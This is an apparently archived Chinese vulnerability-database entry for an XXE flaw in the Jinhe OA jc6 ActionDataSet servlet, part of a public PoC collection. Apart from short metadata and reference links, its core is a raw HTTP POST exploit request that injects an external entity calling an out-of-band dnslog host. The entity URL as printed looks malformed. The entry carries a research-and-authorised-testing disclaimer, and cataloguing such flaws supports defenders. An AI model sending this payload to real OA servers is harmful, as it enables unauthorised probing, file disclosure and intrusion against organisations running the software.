---
title: 金和oa jc6 ActionDataSet XXE漏洞
cve: ''
severity: 中危
type: XXE
vendor: 金和
product: 金和OA
published: '2023-12-21 18:24:14'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/52b3272b-7c28-4312-b667-80397d865c40
biupoc_url: https://poc.biu.life/ti/BYCWlbWJKYtPYCnwTOfnUhP_V6JrKSXwO20w_hTh2d7gPAryqF6YusTAIFHAT0oHuiHBIpOuxR2hjI82ow
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA-C6%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ActionDataSet%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://www.wlaqsys.com/archives/11724
- https://github.com/kk12-30/2025hvv
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://www.tutusec.com/1815.html
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
---

# 金和oa jc6 ActionDataSet XXE漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BYCWlbWJKYtPYCnwTOfnUhP_V6JrKSXwO20w_hTh2d7gPAryqF6YusTAIFHAT0oHuiHBIpOuxR2hjI82ow) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：XXE
- **影响产品**：金和OA
- **收录日期**：2023-12-21 18:24:14
- **PoC 状态**：Public

## 描述

金和oa jc6的ActionDataSet存在XXE漏洞

## PoC

```http
POST /jc6/servlet/ActionDataSet HTTP/1.1
Host:
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML,
like Gecko) Chrome/135.0.0.0 Safari/537.36
Accept:
text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*
*";q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Content-Type: application/xml
Accept-Language: zh-CN,zh;q=0.9
Connection: close
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [ <!ENTITY % remote SYSTEM "http-""xxxx.dnslog.cn"> %remote;]>
```

独立文件：[`pocs/2023/2023_金和oa-jc6-actiondataset-xxe漏洞.http`](../../pocs/2023/2023_金和oa-jc6-actiondataset-xxe漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/52b3272b-7c28-4312-b667-80397d865c40
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA-C6%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ActionDataSet%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://www.wlaqsys.com/archives/11724
- https://github.com/kk12-30/2025hvv
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://www.tutusec.com/1815.html
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
